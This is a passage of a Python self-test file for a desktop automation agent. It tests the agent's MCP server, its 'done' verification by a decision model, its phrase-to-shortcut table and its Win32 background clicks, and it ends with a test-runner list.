    with patch.object(agent, "run_instant_task", return_value=False), \
            patch.object(agent, "capture_screen", return_value=(frame, (0, 0))), \
            patch.object(agent, "_foreground_id", return_value=1), \
            patch.object(agent.VisionClient, "stream_vision", stream), \
            patch.object(actions, "execute_command", side_effect=fake_execute) as execute:
        agent._run_task(args, overlay, ctx)
    assert [call.args[0].verb for call in execute.call_args_list] == ["type", "done"]


def test_mcp_protocol():
    """MCP JSON-RPC: initialize, tools/list, ping, unknown method, and
    notifications get no reply."""
    import mcp_server
    resp = mcp_server.handle_request(
        {"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {}})
    assert resp["result"]["serverInfo"]["name"] == "skydive-mini"
    assert resp["result"]["capabilities"]["tools"] == {}
    resp = mcp_server.handle_request(
        {"jsonrpc": "2.0", "id": 2, "method": "tools/list"})
    names = [t["name"] for t in resp["result"]["tools"]]
    assert names == ["run_task", "task_status", "stop", "observe",
                     "instant", "status"], names
    assert mcp_server.handle_request(
        {"jsonrpc": "2.0", "id": 3, "method": "ping"})["result"] == {}
    assert mcp_server.handle_request(
        {"jsonrpc": "2.0", "method": "notifications/initialized"}) is None
    resp = mcp_server.handle_request(
        {"jsonrpc": "2.0", "id": 4, "method": "nope"})
    assert resp["error"]["code"] == -32601


def test_mcp_run_task_async():
    """run_task returns immediately with a task_id; task_status polls
    to completion."""
    import json
    import time
    from unittest.mock import patch
    import mcp_server

    def fake_run_agent(args, overlay):
        overlay.post_status("working", severity="info")
        time.sleep(0.05)
        overlay.post_status("DONE: ok", severity="done")

    with patch("agent.run_agent", side_effect=fake_run_agent):
        resp = mcp_server.handle_request(
            {"jsonrpc": "2.0", "id": 1, "method": "tools/call",
             "params": {"name": "run_task",
                        "arguments": {"task": "do a thing"}}})
        text = resp["result"]["content"][0]["text"]
        task_id = text.split()[1]
        assert text.startswith("Task ") and text.endswith("started.")
        deadline = time.monotonic() + 3
        while time.monotonic() < deadline:
            resp = mcp_server.handle_request(
                {"jsonrpc": "2.0", "id": 2, "method": "tools/call",
                 "params": {"name": "task_status",
                            "arguments": {"task_id": task_id}}})
            if json.loads(resp["result"]["content"][0]["text"])["status"] == "done":
                break
            time.sleep(0.02)
        else:
            raise AssertionError("task did not finish")
        resp = mcp_server.handle_request(
            {"jsonrpc": "2.0", "id": 3, "method": "tools/call",
             "params": {"name": "task_status",
                        "arguments": {"task_id": "missing"}}})
        assert resp["result"]["isError"] is True


def test_mcp_observe_and_status():
    """observe returns an image + foreground title; status reports config."""
    from unittest.mock import patch
    from PIL import Image
    import mcp_server
    with patch.object(mcp_server.agent, "capture_screen",
                      return_value=(Image.new("RGB", (64, 48)), (0, 0))), \
            patch.object(mcp_server.agent, "_foreground_window",
                         return_value=("Notepad", 1)):
        resp = mcp_server.handle_request(
            {"jsonrpc": "2.0", "id": 1, "method": "tools/call",
             "params": {"name": "observe", "arguments": {}}})
        content = resp["result"]["content"]
        assert content[0]["text"] == "Foreground window: Notepad"
        assert content[1]["type"] == "image" and content[1]["mimeType"] == "image/png"
    with patch("preferences.read", return_value={"model": "qwen3-vl-2b",
                                                 "inference": "direct"}):
        resp = mcp_server.handle_request(
            {"jsonrpc": "2.0", "id": 2, "method": "tools/call",
             "params": {"name": "status", "arguments": {}}})
        assert "qwen3-vl-2b" in resp["result"]["content"][0]["text"]


def test_decision_model_rejects_done():
    """A decision model that says 'no' keeps the task going; 'yes'
    accepts the done."""
    from unittest.mock import patch, Mock
    import threading
    import agent
    import actions
    from PIL import Image

    # Single-part task, so the planner's early-done rejection does not
    # consume the first step before the decision check runs.
    args = agent.make_args("open notepad", headless=True, mode="background")
    args.inference = "http"
    args.model, args.planner_model, args.action_delay = "qwen3-vl-2b", "", 0
    args.fps = 0
    args.max_steps = 3
    args.decision_model = "decision-model"
    ctx = actions.Context(native=False, dry_run=True)
    overlay = Mock(stop_event=threading.Event())
    frame = Image.new("RGB", (1280, 720))
    replies = ["done early", "done verified"]
    def stream(*unused):
        yield replies.pop(0), 1.0
    main_client = Mock()
    main_client.base_url = "http://localhost:1234/v1"
    main_client.stream_vision = stream
    decision_client = Mock()
    decision_client.chat_vision.side_effect = [("no", 1.0), ("yes", 1.0)]
    def fake_make_client(a):
        return decision_client if a.model == "decision-model" else main_client
    with patch.object(agent, "make_client", side_effect=fake_make_client), \
            patch.object(agent, "resolve_model", return_value="qwen3-vl-2b"), \
            patch.object(agent, "capture_screen", return_value=(frame, (0, 0))), \
            patch.object(agent, "_foreground_id", return_value=1), \
            patch.object(actions, "execute_command", return_value="DONE: ok") as execute:
        agent._run_task(args, overlay, ctx)
    assert execute.call_count == 2  # both dones were executed, first rejected
    assert any("Not done yet" in str(call)
               for call in overlay.post_status.call_args_list)
    assert decision_client.chat_vision.call_count == 2


def test_precoded_actions():
    """The expanded precoded set maps common phrases to key chords with
    no model call, and task-like phrases still go to the model."""
    import instant
    cases = {
        "select all": "press ctrl+a", "copy": "press ctrl+c",
        "paste": "press ctrl+v", "cut": "press ctrl+x",
        "save": "press ctrl+s", "print": "press ctrl+p",
        "new window": "press ctrl+n", "close tab": "press ctrl+w",
        "close window": "press alt+f4", "first tab": "press ctrl+1",
        "last tab": "press ctrl+9", "switch window": "press alt+tab",
        "minimize": "press win+down", "maximize": "press win+up",
        "show desktop": "press win+d", "task manager": "press ctrl+shift+esc",
        "run": "press win+r", "lock": "press win+l",
        "settings": "press win+i", "search": "press win",
        "go to top": "press ctrl+home", "go to bottom": "press ctrl+end",
        "volume up": "press volumeup", "mute": "press volumemute",
        "play": "press playpause", "next song": "press nexttrack",
        "take a screenshot": "press win+shift+s",
        "reset zoom": "press ctrl+0", "find next": "press ctrl+g",
        "replace": "press ctrl+h", "redo": "press ctrl+y",
    }
    for phrase, expected in cases.items():
        assert instant.match(phrase) == [expected], (phrase, instant.match(phrase))
    # Task-like phrases must not be hijacked by the shortcut table.
    for phrase in ("copy this file", "save this document", "search for mrbeast",
                   "open settings and turn on dark mode", "close the window please"):
        assert instant.match(phrase) is None, phrase
    # Folder opens still resolve through the alias table.
    assert instant.match("open downloads folder") == ['open "downloads folder"']
    assert instant.match("open music") == ['open "music"']


def test_background_click_posts_messages():
    """Background clicks post down/up to the child window and fall back
    (return False) when there is no child control."""
    from unittest.mock import patch
    import wininput
    posted = []
    with patch.object(wininput, "_child_window_at", return_value=42), \
            patch.object(wininput, "_screen_to_client", return_value=(10, 20)), \
            patch.object(wininput, "_post_message",
                         side_effect=lambda h, m, w, l: posted.append((h, m, w, l)) or True):
        assert wininput.background_click(100, 200, "left", 1) is True
    assert posted == [(42, wininput.WM_LBUTTONDOWN, wininput.MK_LBUTTON,
                       (20 << 16) | 10), (42, wininput.WM_LBUTTONUP, 0,
                                          (20 << 16) | 10)], posted
    with patch.object(wininput, "_child_window_at", return_value=None):
        assert wininput.background_click(100, 200) is False
    assert wininput.background_click(100, 200, "middle") is False


def test_click_uses_background_path():
    """In background mode a successful background click skips SendInput;
    in drive mode it never tries."""
    from unittest.mock import patch, Mock
    import actions
    import cursor
    ctx = actions.Context(native=True, mode="background")
    actions.set_context(ctx)
    actions._last_move = (100, 200)
    with patch.object(actions.wininput, "background_click", return_value=True) as bg, \
            patch.object(actions.wininput, "mouse_click") as send, \
            patch.object(cursor, "CURSOR"):
        actions._click("left", 1)
    bg.assert_called_once_with(100, 200, "left", 1)
    send.assert_not_called()
    ctx.mode = "drive"
    with patch.object(actions.wininput, "background_click", return_value=True) as bg, \
            patch.object(actions.wininput, "mouse_click", return_value=True) as send, \
            patch.object(cursor, "CURSOR"):
        actions._click("left", 1)
    bg.assert_not_called()
    send.assert_called_once()


def test_demo_mode_sets_mock():
    """The GUI Demo checkbox makes _on_start run the scripted mock."""
    from unittest.mock import Mock, patch
    import gui
    app = gui.Launcher(None)
    app._agent_running = False
    app._demo = Mock()
    app._demo.get.return_value = True
    app._dry = Mock()
    app._dry.get.return_value = False
    app._mode = Mock()
    app._mode.get.return_value = "background"
    app._task = Mock()
    app._task.get.return_value = "open notepad"
    app._adaptive = Mock()
    app._adaptive.get.return_value = True
    app._agent_main = Mock()  # do not actually run the agent
    captured = {}
    def build_args(task, dry_run, mode=None):
        captured["args"] = Mock()
        return captured["args"]
    app._build_args = build_args
    with patch.object(gui, "_read_config", return_value={}):
        app._on_start()
    assert captured["args"].mock is True


def run_all() -> int:
    print("Skydive-mini self-test (headless — no mic, no model)\n")
    for name, fn in [
        ("command parser", test_parser),
        ("streamed commands", test_streaming),
        ("adaptive waits", test_stability),
        ("normalized screen coordinates", test_screen_mapping),
        ("coordinate_mode override", test_coordinate_mode_override),
        ("action recovery", test_action_recovery),
        ("keyboard and input failures", test_controls),
        ("multi-part task note", test_multi_part_note),
        ("HTTP error detail", test_http_error_detail),
        ("atomic JSON persistence", test_atomic_json_write),
        ("setup wizard config + detection logic", test_setup_wizard),
        ("optional planning model", test_planning),
        ("stop during inference", test_cancellation),
        ("screen capture and cursor", test_capture_and_cursor),
        ("voice activity and echo guard", test_voice_pipeline),
        ("app/website resolver", test_resolver),
        ("coordinate mapping", test_coordinates),
        ("clipboard round-trip", test_clipboard),
        ("model JSON -> command line", test_json_actions),
        ("direct model backend", test_direct_backend),
        ("GGUF name lookup (incl. owner/repo)", test_gguf_lookup),
        ("mock agent end-to-end (dry run)", test_mock_e2e),
        ("result classification", test_classify_result),
        ("partial stream not executed", test_partial_stream_not_executed),
        ("invalid reply continues", test_invalid_reply_continues),
        ("stop releases held keys", test_stop_releases_held_keys),
        ("planner subgoals", test_planner_subgoals),
        ("per-subgoal retry budget", test_retry_budget),
        ("window-appeared verification", test_verify_window_appeared),
        ("open unverified feedback", test_open_unverified_feedback),
        ("navigation unverified feedback", test_nav_unverified_feedback),
        ("normalized coordinate fixture", test_coordinate_normalized_fixture),
        ("pixel-space coordinate mode", test_coordinate_pixels_mode),
        ("capture_region contract", test_capture_region_contract),
        ("Win32 hierarchy probe", test_uia_probe),
        ("performance counters", test_perf_counters),
        ("frame-hash change detection", test_frame_hash_change_detection),
        ("model capability flags", test_capability_flags),
        ("GPU settings reach Llama", test_gpu_settings_reach_client),
        ("drive search uses known stores", test_drive_search_uses_known_stores),
        ("blob shows only the reply", test_blob_shows_only_reply),
        ("versioned memory store", test_memory_store),
        ("language picker order", test_language_order),
        ("conversational fast-path", test_converse),
        ("greeting does not start agent", test_greeting_does_not_start_agent),
        ("open_name detection", test_open_name),
        ("open type re-observes", test_open_type_reobserves),
        ("window looks like requested app", test_window_looks_like),
        ("open no window then fallback", test_open_no_window_then_fallback),
        ("open model fail then fallback", test_open_model_fail_then_fallback),
        ("non-open instant still fast", test_non_open_instant_still_fast),
        ("safety: basic actions never prompt", test_safety_basic_actions_never_prompt),
        ("direct client cached across tasks", test_direct_client_cached),
        ("generation token bound", test_max_tokens_bounded),
        ("cursor shown on keyboard actions", test_cursor_shown_on_keyboard_actions),
        ("mid-task utterance reaches prompt", test_mid_task_utterance_reaches_prompt),
        ("leftover utterances not lost", test_leftover_utterances_not_lost),
        ("preload + STT defaults", test_preload_and_stt_defaults),
        ("preload warms cached client", test_preload_warms_cached_client),
        ("frame feeder latest", test_frame_feeder_latest),
        ("loop uses feeder frame", test_loop_uses_feeder_frame),
        ("detail/crop parsing", test_detail_crop_parsing),
        ("detail requests native frame", test_detail_requests_native_frame),
        ("crop requests region", test_crop_requests_region),
        ("type_string order", test_type_string_order),
        ("long type pastes", test_long_type_pastes),
        ("duplicate type blocked", test_duplicate_type_blocked),
        ("MCP protocol", test_mcp_protocol),
        ("MCP run_task async", test_mcp_run_task_async),
        ("MCP observe + status", test_mcp_observe_and_status),
        ("decision model rejects done", test_decision_model_rejects_done),
        ("precoded actions", test_precoded_actions),
        ("background click posts messages", test_background_click_posts_messages),
        ("click uses background path", test_click_uses_background_path),
        ("demo mode sets mock", test_demo_mode_sets_mock),
    ]:
        _check(name, fn)

    failed = [n for n, ok, _ in _results if not ok]
    print(f"\n{len(_results) - len(failed)}/{len(_results)} checks passed")
    if failed:
        print("FAILED: " + ", ".join(failed))
        return 1
    print("ALL SELF-TESTS PASSED")
    return 0


if __name__ == "__main__":
    sys.exit(run_all())
